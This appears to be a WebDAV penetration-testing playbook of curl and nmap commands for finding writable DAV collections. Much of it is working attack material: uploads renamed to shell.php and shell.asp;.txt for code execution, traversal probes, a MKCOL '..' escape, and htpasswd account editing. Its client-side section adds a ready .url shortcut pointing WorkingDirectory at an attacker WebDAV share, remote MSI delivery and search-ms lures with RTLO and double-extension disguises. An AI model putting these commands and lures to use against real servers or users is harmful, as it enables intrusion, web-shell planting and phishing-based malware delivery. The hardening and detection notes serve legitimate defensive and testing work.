# WebDAV Pentest Field Playbook

## Preconditions and Scope

| Item | Requirement |
|---|---|
| Authorization | Written authorization covering the target host(s), the DAV paths, and any credential testing |
| Credentials | Valid username/password for the collection, or client cert / NTLM / app-specific creds if Basic is not offered |
| Collection | Disposable, in-scope collection for write tests; unique marker names per probe |
| Tooling | `curl`, `nmap` (http-webdav-scan), `davtest`, `cadaver`; `htpasswd` + `wget` for post-creds checks |
| Environment | `curl --path-as-is` for verb-specific path probes; avoid `Depth: infinity` on production trees |
| Lockout | Know the authentication scheme and lockout policy before spraying credentials |

Notes: `Allow`/`Public` headers are hints only — a method can be advertised but denied to the current principal, hidden from the header yet routed by another component, or permitted only beneath a specific collection. PROPFIND success is normally `207 Multi-Status`; parse per-resource `<status>` elements, not just the outer status.

## Discovery and Write-Capability Verification

**When to use:** Any HTTP(S) server with a WebDAV-looking collection, or an unknown server where you need to confirm DAV is enabled and writable before attempting code execution paths.

1. Enumerate DAV support with the Nmap script (OPTIONS + PROPFIND; may leak internal names in DAV XML):

```
nmap -p80,443 --script http-webdav-scan \
--script-args http-webdav-scan.path='/dav/'
```

2. Confirm OPTIONS and enumerate with PROPFIND at depth 0 and 1:

```
curl -isku 'user:password' -X OPTIONS 'https://target.example/dav/'
curl -isku 'user:password' -X PROPFIND -H 'Depth: 0' \
-H 'Content-Type: application/xml' --data ' ' \
'https://target.example/dav/'
curl -isku 'user:password' -X PROPFIND -H 'Depth: 1' \
'https://target.example/dav/'
```

3. Read `DAV:`/`MS-Author-Via`/`Allow` headers to identify verb set and (on IIS) the filter handler.

**Depth guidance:** `Depth: 0` fingerprints one resource, `Depth: 1` enumerates immediate children, `Depth: infinity` traverses recursively and is expensive — avoid on production.

## WebDAV Write Primitives

**When to use:** Confirm the principal can create, overwrite, copy, move, and delete — the basis for both data integrity testing and upload-to-RCE attempts.

1. Create a unique marker file in a disposable collection, then exercise each verb with `Overwrite: F`.
2. Interpret results: `201` = created, `204` = existing destination overwritten, `412` = overwrite refused.
3. Always GET/PROPFIND the destination and compare bytes; never trust the client summary.

```
base='https://target.example/dav'; auth='user:password'; n="ht-$RANDOM"
printf 'webdav-marker\n' > "/tmp/$n.txt"
curl -isku "$auth" -X PUT --data-binary @"/tmp/$n.txt" "$base/$n.txt"
curl -isku "$auth" -X COPY -H "Destination: $base/$n.copy" -H 'Overwrite: F' "$base/$n.txt"
curl -isku "$auth" -X MOVE -H "Destination: $base/$n.moved" -H 'Overwrite: F' "$base/$n.copy"
curl -sku "$auth" "$base/$n.moved"; curl -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/$n.moved"
curl -isku "$auth" -X DELETE "$base/$n.moved"; curl -isku "$auth" -X DELETE "$base/$n.txt"
```

## Bypass Upload Extension Restrictions

**When to use:** The server accepts uploads but blocks or strips executable extensions, and you need to determine whether a non-executable file can be renamed/copied into an executable one.

| Technique | Condition | Action |
|---|---|---|
| Direct executable extension | Extension not filtered | Upload with executable extension directly |
| Rename via MOVE | Source upload allowed, rename allowed | Upload `.txt`, then MOVE to executable extension |
| Copy + extension change | COPY allowed, PUT to new name blocked | Upload `.txt`, COPY to executable extension, then DELETE source |

```
curl -T 'shell.txt' "http://$ip/"
curl -X MOVE --header "Destination: http://$ip/shell.php" "http://$ip/shell.txt"
```

**Verification note:** A successful access test for `.txt` or `.html` proves retrievability only — it does not prove server-side execution.

## DavTest

**When to use:** Batch-test which extensions can be uploaded and whether the resulting resource is retrievable or executed.

```
davtest [-auth user:password] -move -sendbd auto -url http://
davtest [-auth user:password] -sendbd auto -url http://
```

- `-move`: upload `.txt` and attempt move to other extensions.
- Without `-move`: attempt every extension.

## Cadaver

**When to use:** Manual, exploratory upload/move/copy/delete when scripted checks are ambiguous or you need to see live responses.

```
cadaver
```

## IIS5/6 WebDAV Extension-Filter Bypass

**When to use:** Lab-only, obsolete IIS 5/6 with wildcard ASP mappings and DAV extension filtering. Not expected on current IIS.

1. Upload payload with `.txt` extension.
2. Copy or move it to a name containing `.asp;` (e.g. `shell.asp;.txt`).
3. Request the renamed resource directly.

```
curl -X MOVE --header "Destination: http://$ip/shell.asp;.txt" "http://$ip/shell.txt"
```

**Verification note:** Some clients report the MOVE as failed even though the destination was created — confirm with PROPFIND or a follow-up GET rather than one status display.

## Verb-Specific Path Normalization and Authorization

**When to use:** A GET-only filter appears to protect the DAV namespace, or you need to confirm whether canonicalization/authorization is applied consistently to PROPFIND, PUT, DELETE, COPY, and MOVE.

**Precondition:** A sacrificial in-scope collection, a client that preserves the raw request target (`curl --path-as-is`), and valid credentials.

1. Compare separator and dot-segment handling across verbs: slash, backslash, percent-encoded separator, duplicate separator, dot-segment.
2. Use `--path-as-is` so the client does not normalize the path before sending.
3. Keep probes inside the sacrificial collection until behavior is understood.

```
base='https://target.example/dav'; auth='user:password'
curl --path-as-is -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/a/../probe"
curl --path-as-is -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/a%5c..%5cprobe"
curl --path-as-is -isku "$auth" -X PROPFIND -H 'Depth: 0' "$base/a\\..\\probe"
```

**Reference case (PaperCut, CVE-2023-39143):** a third-party servlet sanitized forward slashes while Jetty passed backslashes and Windows treated them as separators. The mismatch enabled traversed PROPFIND, PUT, and DELETE even though a separate filter blocked GET — proof that a GET-only filter does not protect a DAV namespace.

## COPY/MOVE Dual Authorization Targets

**When to use:** Whenever COPY or MOVE is permitted — both the Request-URI source and the Destination URI are authorization targets.

1. Confirm normalization, tenant boundaries, and access control are enforced on **both** source and destination.
2. Compare accepted destination forms: absolute-URI vs same-origin (relative) destination.
3. Use `Overwrite: F` and unique names so nothing existing is replaced.

```
base='https://target.example/dav'; auth='user:password'; n="cm-$RANDOM"
curl -isku "$auth" -X MOVE -H "Destination: $base/$n.dest" -H 'Overwrite: F' "$base/$n.src"
curl -isku "$auth" -X MOVE -H "Destination: $base/$n.dest" -H 'Overwrite: F' "$base/$n.src"
```

**Hardening guidance (reportable):** disable unused DAV verbs; keep writable DAV storage outside executable web roots; reject ambiguous separators before routing; authorize only after a single canonicalization step; enforce identical containment rules on source and destination; cap recursive PROPFIND, XML body size, upload size, and storage quota.

## Stateful MKCOL Traversal (VFS Node Escape)

**When to use:** A rclone-style `serve webdav` deployment (or equivalent VFS-backed DAV) where PUT fails due to a missing parent but MKCOL succeeds. Effect depends on the backend's path-joining behavior; local backends did not escape in the disclosed case.

**Preconditions:** Writable DAV endpoint, backed by a nonempty subdirectory, backend that collapses joined paths, a known sibling directory for verification, and a disposable instance — never point this at a known existing filename, as the primitive may overwrite it.

1. Create a virtual directory named `..` via MKCOL.
2. Write through that node.
3. Inspect the backing store directly (not via GET/PROPFIND, which can remain confined).

```
base='http://127.0.0.1:8180'; marker="dav-probe-$RANDOM.txt"
curl --path-as-is -i -X MKCOL "$base/.."
curl --path-as-is -i -X PUT --data-binary 'dav-marker' "$base/../$marker"
# Verify whether the marker appeared beside the served root in the backing store.
```

**Statefulness note:** this is a write test, not a file-read test — GET and PROPFIND may stay confined while PUT escapes. Patched handlers reject the `..` component before it becomes a VFS node.

## Pre-Existing Symlinks Below the Shared Root

**When to use:** PROPFIND reveals a symlink entry beneath the shared directory pointing outside it.

**Precondition:** The symlink must already exist — ordinary DAV requests do not create it. GET only against a harmless known file beneath it; PUT only against a disposable target whose backing path you control.

1. Enumerate the share with PROPFIND and look for link-type entries.
2. GET a harmless known file beneath the symlink to confirm it resolves outside.
3. Only if authorized and the target is controlled, PUT a marker to test whether the server follows the link and writes outside the share (with the DAV process's permissions).

```
curl -isku "$auth" -X PROPFIND -H 'Depth: 1' "$base/"
```

## Post-Credential Audit: Apache WebDAV

**When to use:** You hold authorized host access and want to locate the DAV virtual host, its auth mechanism, and the credential store.

1. Inspect enabled vhost files — common path:

```
/etc/apache2/sites-enabled/000-default
```

2. Typical directives to look for:

```
ServerAdmin webmaster@localhost
Alias /webdav /var/www/webdav

DAV On
AuthType Digest
AuthName "webdav"
AuthUserFile /etc/apache2/users.password
Require valid-user
```

3. `AuthUserFile` identifies the password file (e.g. `/etc/apache2/users.password`). Such files hold usernames and password verifiers, not plaintext.
4. Preserve permissions; crack or modify verifiers only within engagement scope.
5. With authorization, audit a verifier or add/update an account:

```
htpasswd /etc/apache2/users.password
```

6. Confirm the new credentials work:

```
wget --user --ask-password http://domain/path/to/webdav/ -O - -q
```

## Client-Side WebDAV Delivery (Windows)

**When to use:** assessing or hardening the Windows client, or building a phishing/initial-access chain using a remote WebDAV share as the working directory or payload source.

**Preconditions:** Target Windows host with the `WebClient` service available; path must resolve through WebClient (`davclnt.dll` traffic).

Common remote path forms:

```
\\host\share
\\host@80\share
\\host@ssl@443\DavWWWRoot\share
```

### Internet Shortcut (.url) with Remote WorkingDirectory

**When to use:** the parent binary resolves a child or dependency by bare filename from its current working directory — remote search-path execution gadget (CVE-2025-33053 and related chains).

1. Build the shortcut so `WorkingDirectory` points at the attacker-controlled WebDAV share.
2. Name the remote payload exactly as the child/dependency the parent requests by bare name (`route.exe`, `netsh.exe`, `ping.exe`).
3. Target binaries that run without mandatory arguments and later call `CreateProcess`/`ShellExecute` with a bare name; a fully qualified path inside the binary defeats the chain.
4. `ShowCommand=7` starts the signed binary minimized; `IconFile`/`IconIndex` make the shortcut resemble a PDF/browser/document.

```
[InternetShortcut]
URL=C:\Program Files\Internet Explorer\iediagcmd.exe
WorkingDirectory=\\attacker@ssl@443\DavWWWRoot\share
ShowCommand=7
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
IconIndex=13
```

**Lab discovery:** create several `.url` files all pointing `WorkingDirectory` at the same share, then upload harmless test executables named after likely child processes/dependencies. Any shortcut that launches the remote test binary identifies another candidate LOLBin.

**Patch note:** patched Windows releases fix the documented chain; the audit lesson (remote working directory as search path) still applies generally.

### Remote MSI via WebDAV UNC Path

**When to use:** delivering an installer from a WebDAV share — the reported chain used an LNK that launched an FTP local-command stager, which then invoked `msiexec /i` on an MSI at a `\\host@SSL\share\package.msi` path.

1. Host the MSI in the WebDAV share.
2. Deliver a lure (shortcut/LNK) that leads to the folder and invokes the stager.
3. Trigger `msiexec /i` against the UNC/WebDAV MSI path.

**Notes:** `/qn` suppresses the Windows Installer UI, not any elevation prompt; execution does not inherently elevate the installer; the path must resolve through WebClient.

### search-ms: and .library-ms Lures

**When to use:** rendering a remote WebDAV/UNC directory as Explorer search results instead of a direct download.

```
search-ms:displayname=Search Results in \\attacker@80\Downloads\Docs&query=*.scr&crumb=location:\\attacker@80\Downloads\Docs
```

**When to use (library-ms):** pointing Explorer at an external UNC/WebDAV location via a `.library-ms` file.

Common companions:

| Technique | Note |
|---|---|
| RTLO / U+202E | Filename rendered reversed |
| Double extension | `report.pdf.scr` |
| Whitespace padding | Space/tab padding before `.exe` / `.scr` |
| Fake icons | PDF / Office / browser icons on the lure |

### Client-Side Detection Ideas

- `.url` files containing `WorkingDirectory=\\\\...@80\\`, `@ssl@443`, or `DavWWWRoot`.
- WebClient service start events followed by `davclnt.dll` network activity.
- Trusted Windows binaries spawning children whose image path is a UNC/WebDAV location.
- Explorer or browser activity immediately opening `search-ms:` or `.library-ms` references to external shares.
- Remote executables masquerading as documents via RTLO, double extensions, or long whitespace padding.
